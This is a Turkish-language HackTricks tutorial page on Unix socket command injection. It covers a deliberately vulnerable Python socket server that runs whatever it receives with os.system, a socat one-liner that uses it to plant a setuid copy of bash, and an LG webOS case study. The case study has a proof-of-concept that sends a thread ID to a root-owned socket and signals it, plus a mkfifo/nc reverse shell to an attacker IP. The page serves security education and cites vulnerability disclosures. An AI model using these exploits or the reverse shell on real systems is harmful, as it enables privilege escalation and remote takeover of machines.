# <span class="translation-source-anchor" id="socket-command-injection"></span>Soket Komut Enjeksiyonu

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="socket-binding-example-with-python"></span>Python ile soket bağlama örneği

Aşağıdaki örnekte bir **Unix soketi oluşturulur** (`/tmp/socket_test.s`) ve **alınan** her şey `os.system` tarafından **çalıştırılır** .Bununla gerçek dünyada karşılaşmayacağınızı biliyorum, ancak bu örneğin amacı, Unix soketlerini kullanan kodun nasıl göründüğünü ve en kötü senaryoda girdinin nasıl yönetileceğini görmektir.

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

Kodu python ile **çalıştırın** : `python s.py` ve **soketin nasıl dinlediğini kontrol edin**:

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**Sömür**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>Vaka incelemesi: Root tarafından sahip olunan UNIX soketinde sinyalle tetiklenen ayrıcalık yükseltme (LG webOS)

Bazı ayrıcalıklı arka plan hizmetleri, güvenilmeyen girdileri kabul eden ve ayrıcalıklı eylemleri iş parçacığı kimliklerine ve sinyallere bağlayan, root tarafından sahip olunan bir UNIX soketini kullanıma açar. Protokol ayrıcalıksız bir istemcinin hangi yerel iş parçacığının hedefleneceğini etkilemesine izin veriyorsa, ayrıcalıklı bir kod yolunu tetikleyip ayrıcalıklarınızı yükseltebilirsiniz.<sup>[[1]](#references)[[2]](#references)</sup>

Birincil teknik yazı ve güvenlik açığı bildirimi aşağıdaki akışı açıklıyor.<sup>[[1]](#references)[[2]](#references)</sup>

Gözlemlenen örüntü:
- Root tarafından sahip olunan bir sokete bağlanın (ör. /tmp/remotelogger).
- Bir iş parçacığı oluşturun ve yerel iş parçacığı kimliğini (TID) alın.
- Bir istek olarak TID'yi (paketlenmiş biçimde) ve dolgu verisini gönderin; bir onay alın.
- Ayrıcalıklı davranışı tetiklemek için bu TID'ye belirli bir sinyal gönderin.

Aşağıdaki kısaltılmış PoC bu akışı yansıtır.<sup>[[1]](#references)[[2]](#references)</sup>
Minimal PoC taslağı:

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

Bunu root kabuğuna dönüştürmek için basit bir adlandırılmış kanal + nc örüntüsü kullanılabilir.<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

Notes:
- Bu tür hatalar, ayrıcalıksız istemci durumundan (TID'ler) türetilen değerlere güvenilmesinden ve bunların ayrıcalıklı sinyal işleyicilerine veya mantığına bağlanmasından kaynaklanır.<sup>[[1]](#references)</sup>
- Sokette kimlik bilgisi denetimleri uygulayarak, ileti biçimlerini doğrulayarak ve ayrıcalıklı işlemleri dışarıdan sağlanan iş parçacığı kimliklerinden ayırarak sistemi sağlamlaştırın.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Eğlence için webOS'a jailbreak (sadece eğlencesine)](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [LG WebOS TV Yol Geçişi, Kimlik Doğrulama Atlatma ve Cihazın Tamamen Ele Geçirilmesi (SSD Güvenlik Açığı Bildirimi)](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
